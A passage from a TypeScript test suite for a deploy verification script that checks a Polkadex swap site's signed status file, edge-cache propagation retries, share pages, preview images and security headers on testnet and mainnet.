  test('served but different from what this Mac published: FAIL that says someone may have published since', () => {
    const r = run({ resolvers: DIG_OK, deployedStatus: '{"body":"{\\"seq\\":1}","sigs":[]}' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: status\.json served differs from \.deploy\/history\/testnet-status\.json/);
  });
  test('an old .deploy/site/status.json (from a deploy before KV) is not what the check compares with', () => {
    const r = run({ resolvers: DIG_OK, oldSiteStatus: '{"old":1,"sigs":[]}' });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: status\.json served from KV/);
  });
  test('served without no-store, without CORS or not as JSON: each is a FAIL (the Worker sets all three)', () => {
    const r = run({ resolvers: DIG_OK, statusHeaders: 'HTTP/2 200\r\ncache-control: public, max-age=3600\r\ncontent-type: text/html\r\n' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: status\.json is not served with Cache-Control no-store/);
    expect(r.out).toMatch(/FAIL verify-live: status\.json is not readable cross-origin/);
    expect(r.out).toMatch(/FAIL verify-live: status\.json is not served as application\/json/);
  });
  test('an unprovisioned release without a published status permits a missing file', () => {
    const r = run({ resolvers: DIG_OK, keys: 'empty', noStatus: true });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/no signed status\.json is served; new swaps stay off until one is published to KV \(status-publish\.sh\)/);
  });
});

describe('clean-runner status verification (#208)', () => {
  test.each(['valid', 'halt'] as const)('accepts a signed %s and checks the exact response once', scenario => {
    const r = run({ resolvers: DIG_OK, statusBody: signed(scenario) });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toContain('the app accepts this status file for polkadex-testnet');
    expect(r.calls.split('\n').filter(url => url.endsWith('/status.json'))).toHaveLength(1);
  });
  test.each([
    ['missing', { noStatus: true }],
    ['invalid JSON', { statusBody: '{"sigs":' }],
    ['unsigned', { statusBody: '{"body":"{}","sigs":[]}' }],
    ['one signature', { statusBody: signed('oneSignature') }],
    ['invalid signatures', { statusBody: signed('badSignature') }],
    ['wrong network', { statusBody: signed('wrongNetwork') }],
    ['below release floor', { keys: 'higherFloor' }],
    ['partially configured keys', { keys: 'partial', noStatus: true }],
    ['network failure before ceremony', { keys: 'empty', fail: 'status.json|28|curl: (28) timeout\n' }],
    ['malformed status before ceremony', { keys: 'empty', statusBody: 'not a file' }],
    ['testnet response on mainnet', { mainnet: true, statusBody: valid }],
    ['invalid but identical to history', { statusBody: '{"sigs":[]}', deployedStatus: '{"sigs":[]}' }],
  ] as const)('rejects %s', (_name, setup) => {
    const r = run({ resolvers: DIG_OK, ...setup });
    expect(r.code, r.out).toBe(1);
    expect(r.out).toContain('FAIL verify-live: status.json');
    expect(r.out).not.toContain('serves this release unchanged');
  });
});

describe('verify-live.sh: edge propagation after a deploy (seen 2026-11-20)', () => {
  const POOL = 'assets/Pool-def.js';
  test('lazy assets and the manifest that are not there yet for a few tries, then are: passes, and says which try was clean', () => {
    const r = run({ resolvers: DIG_OK, flaky: `${POOL}|2|404\nrelease-manifest.json|3|404\n` });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: swap-testnet\.polkadex\.ee serves this release unchanged/);
    expect(r.out).toMatch(/content checks were clean on try 4 of 6/);
    expect(r.out).not.toMatch(/FAIL|propagating:/);
  });
  test('the old file served for a few tries, then the right one: passes', () => {
    const r = run({ resolvers: DIG_OK, flaky: `${POOL}|2|old-pool.js\nrelease-manifest.json|1|old-manifest.json\n`, stale: { 'old-pool.js': 'export const pool = 0;\n', 'old-manifest.json': '{}\n' } });
    expect(r.code, r.out).toBe(0);
    expect(r.out).not.toMatch(/FAIL/);
  });
  test('a file that is wrong on every try is a real mismatch: fails, says so, and never says propagating', () => {
    const r = run({ resolvers: DIG_OK, site: { [POOL]: 'export const pool = 2;\n' } });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: assets\/Pool-def\.js served differs from the release manifest/);
    expect(r.out).toMatch(/FAIL verify-live: the same content problems appeared on all 6 tries: this is a real mismatch, not propagation/);
    expect(r.out).not.toMatch(/still propagating|serves this release unchanged/);
    expect(r.calls.split('\n').filter((l) => l.endsWith('/Pool-def.js'))).toHaveLength(6);
  });
  test('still changing on the last try (the edge has not settled): fails with "still propagating", distinct from a mismatch', () => {
    const r = run({ resolvers: DIG_OK, flaky: `${POOL}|99|404\nrelease-manifest.json|3|404\n` });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: still propagating: the failing content checks changed between the 6 tries/);
    expect(r.out).not.toMatch(/real mismatch/);
    expect(r.out).not.toMatch(/serves this release unchanged/);
  });
  test('a different problem set after the first try is still never a pass', () => {
    const r = run({ resolvers: DIG_OK, site: { [POOL]: 'export const pool = 2;\n' }, flaky: 'release-manifest.json|1|404\n' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: assets\/Pool-def\.js served differs/);
  });
  test('the wait is bounded: at most 5 pauses of 1 to 5 x the base per phase (150 s at the default 10), 300 s in all', () => {
    const r = run({ resolvers: DIG_OK, site: { [POOL]: 'export const pool = 2;\n' }, liveVersion: '{"commit": "abc1234"}\n', sleepSeconds: '10' });
    expect(r.code).toBe(1);
    expect(r.sleeps).toEqual([10, 20, 30, 40, 50]);
    const v = run({ resolvers: DIG_OK, fail: 'version.json|6|curl: (6) boom\n', sleepSeconds: '10' });
    expect(v.sleeps.slice(0, 5)).toEqual([10, 20, 30, 40, 50]);
    expect(v.sleeps.reduce((a, b) => a + b, 0)).toBeLessThanOrEqual(300);
  });
  test('a clean first try waits for nothing', () => {
    const r = run({ resolvers: DIG_OK, sleepSeconds: '10' });
    expect(r.code, r.out).toBe(0);
    expect(r.sleeps).toEqual([]);
  });
});

// Issue #187 (DECISIONS 285): each tab has a share address (/pool) served from dist/pool.html by the static asset
// layer (no Worker request), with the security headers of _headers and no-cache; /pool/ redirects to /pool
// (html_handling auto-trailing-slash), and every page's preview image answers 200 image/png.
describe('verify-live.sh: share pages and preview images', () => {
  test('a clean run checks /pool, /pool/ and both preview images, and hashes the share page and images as listed', () => {
    const r = run({ resolvers: DIG_OK, share: true });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: all 7 files in the release manifest are served byte-identical/);
    expect(r.out).toContain('OK   verify-live: / names its preview image https://swap-testnet.polkadex.ee/og/swap.png, served as image/png');
    expect(r.out).toContain('OK   verify-live: /pool is served with the security headers and no-cache, /pool/ redirects to it, and its preview image https://swap-testnet.polkadex.ee/og/pool.png is served as image/png');
    const calls = r.calls.split('\n');
    for (const u of ['/pool', '/pool/', '/og/pool.png', '/og/swap.png']) expect(calls, u).toContain(`https://${HOST}${u}`);
    expect(calls).not.toContain(`https://${HOST}/pool.html`);
  });
  test('a share page served with other bytes fails like any release file, naming it', () => {
    const r = run({ resolvers: DIG_OK, share: true, site: { 'pool.html': `${SHARE_PAGE}<!-- injected -->` } });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: pool\.html served differs from the release manifest/);
  });
  test('a preview image that is missing or not a PNG fails, naming the page and the address', () => {
    const missing = run({ resolvers: DIG_OK, share: true, remove: ['og/pool.png'] });
    expect(missing.code).toBe(1);
    expect(missing.out).toMatch(/FAIL verify-live: could not fetch the preview image of \/pool, https:\/\/swap-testnet\.polkadex\.ee\/og\/pool\.png \(curl exit 22, HTTP 404: /);
    const html = run({ resolvers: DIG_OK, share: true, ogHeaders: 'HTTP/2 200\r\ncontent-type: text/html\r\n' });
    expect(html.code).toBe(1);
    expect(html.out).toContain('FAIL verify-live: the preview image of /pool, https://swap-testnet.polkadex.ee/og/pool.png, is not served as image/png (content-type: text/html)');
    expect(html.out).toContain('FAIL verify-live: the preview image of /, https://swap-testnet.polkadex.ee/og/swap.png, is not served as image/png (content-type: text/html)');
  });
  test('a page whose og:image is not on this site under /og/ fails', () => {
    const off = run({ resolvers: DIG_OK, share: true, sharePage: SHARE_PAGE.replace('https://swap-testnet.polkadex.ee/og/pool.png', 'https://cdn.example/pool.png') });
    expect(off.code).toBe(1);
    expect(off.out).toContain('FAIL verify-live: dist/pool.html names no preview image under https://swap-testnet.polkadex.ee/og/ (og:image: https://cdn.example/pool.png)');
    expect(off.calls).not.toContain('cdn.example');
  });
  test('a share page without the security headers or without no-cache fails, naming what is missing', () => {
    const r = run({ resolvers: DIG_OK, share: true, shareHeaders: 'HTTP/2 200\r\ncache-control: public, max-age=31536000, immutable\r\n' });
    expect(r.code).toBe(1);
    expect(r.out).toContain("FAIL verify-live: /pool has no CSP response header with frame-ancestors 'none'");
    expect(r.out).toContain('FAIL verify-live: /pool is not served with no-cache (cache-control: public, max-age=31536000, immutable)');
  });
  test('a share page gets every security header of the root, with the root\'s exact CSP header (review of #187)', () => {
    const r = run({ resolvers: DIG_OK, share: true, shareHeaders: ['HTTP/2 200', "content-security-policy: default-src *; frame-ancestors 'none'", 'x-content-type-options: nosniff', 'cache-control: no-cache', ''].join('\r\n') });
    expect(r.code).toBe(1);
    expect(r.out).toContain("FAIL verify-live: /pool has a CSP response header that differs from the root's (content-security-policy: default-src *; frame-ancestors 'none')");
    expect(r.out).toContain('FAIL verify-live: /pool is served without X-Frame-Options DENY');
    expect(r.out).toContain('FAIL verify-live: /pool is served without Referrer-Policy no-referrer');
    expect(r.out).toContain('FAIL verify-live: /pool is served without a Permissions-Policy');
    expect(r.out).toContain('FAIL verify-live: /pool is served without Strict-Transport-Security');
    const same = run({ resolvers: DIG_OK, share: true, shareHeaders: GOOD_INDEX_HEADERS });
    expect(same.code, same.out).toBe(0);
  });
  test('a preview image a browser or crawler may keep (no no-cache) fails, naming the page and the address (review of #187)', () => {
    const r = run({ resolvers: DIG_OK, share: true, ogHeaders: 'HTTP/2 200\r\ncontent-type: image/png\r\ncache-control: public, max-age=31536000, immutable\r\n' });
    expect(r.code).toBe(1);
    expect(r.out).toContain('FAIL verify-live: the preview image of /, https://swap-testnet.polkadex.ee/og/swap.png, is not served with no-cache (cache-control: public, max-age=31536000, immutable)');
    expect(r.out).toContain('FAIL verify-live: the preview image of /pool, https://swap-testnet.polkadex.ee/og/pool.png, is not served with no-cache (cache-control: public, max-age=31536000, immutable)');
    const none = run({ resolvers: DIG_OK, ogHeaders: 'HTTP/2 200\r\ncontent-type: image/png\r\n' });
    expect(none.out).toContain('FAIL verify-live: the preview image of /, https://swap-testnet.polkadex.ee/og/swap.png, is not served with no-cache (no Cache-Control header)');
  });
  test('on mainnet /faucet is a 404 (the Faucet tab is testnet only); a mainnet site that serves it fails (review of #187)', () => {
    const r = run({ resolvers: DIG_OK, mainnet: true, share: true });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toContain('OK   verify-live: /faucet answers 404 on mainnet (the Faucet tab is testnet only)');
    expect(r.calls.split('\n')).toContain('https://swap.polkadex.ee/faucet');
    const served = run({ resolvers: DIG_OK, mainnet: true, share: true, site: { 'faucet.html': '<!doctype html>' } });
    expect(served.code).toBe(1);
    expect(served.out).toContain('FAIL verify-live: /faucet answered HTTP 200 on mainnet, want 404 (the Faucet tab is testnet only)');
    const testnet = run({ resolvers: DIG_OK, share: true });
    expect(testnet.out).not.toContain('/faucet answers 404');
  });
  test('/pool/ that does not redirect to /pool fails, naming html_handling', () => {
    const r = run({ resolvers: DIG_OK, share: true, slash404: true });
    expect(r.code).toBe(1);
    expect(r.out).toContain('FAIL verify-live: /pool/ answered HTTP 404, want a redirect to /pool (wrangler.jsonc assets.html_handling "auto-trailing-slash")');
  });
});

describe('daily testnet verification from a clean runner (#228)', () => {
  test('checks the exact response with the release verifier and keeps the header checks', () => {
    const statusBody = '{"body":"verified fixture","sigs":[]}';
    const r = run({ daily: true, statusBody });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toContain('release verifier read served bytes');
    for (const args of r.args.split('\n').filter(line => line.includes('https://'))) expect(args).toContain('--max-time 20');
    expect(r.calls.split('\n').filter((l) => l.endsWith('/status.json'))).toHaveLength(1);
    expect(run({ daily: true, statusBody, statusHeaders: 'HTTP/2 200' }).code).toBe(1);
  });
  test('a missing, malformed or rejected status fails even without local history', () => {
    for (const setup of [{ noStatus: true }, { statusBody: 'invalid' }, { statusBody: '{"sigs":[]}' }]) {
      const r = run({ ...setup, daily: true });
      expect(r.code, r.out).toBe(1);
      expect(r.out).toContain('FAIL verify-live: status.json');
    }
  });
  test('mainnet has the same daily check (#496)', () => {
    const r = run({ daily: true, mainnet: true, resolvers: DIG_OK, share: true, statusBody: '{"body":"verified fixture","sigs":[]}' });
    expect(r.out).toContain('release verifier read served bytes'); expect(r.out).not.toContain('release directory');
    expect(run({ daily: true, mainnet: true, resolvers: DIG_OK, share: true, noStatus: true }).out).toContain('FAIL verify-live: status.json');
  });
  test('the daily runner owns the retry budget for content and version reads', () => {
    for (const path of ['version.json', 'release-manifest.json']) {
      const r = run({ daily: true, fail: `${path}|28|curl: (28) timed out\n` });
      expect(r.code).toBe(1);
      expect(r.calls.split('\n').filter((l) => l.endsWith('/' + path))).toHaveLength(1);
    }
  });
});
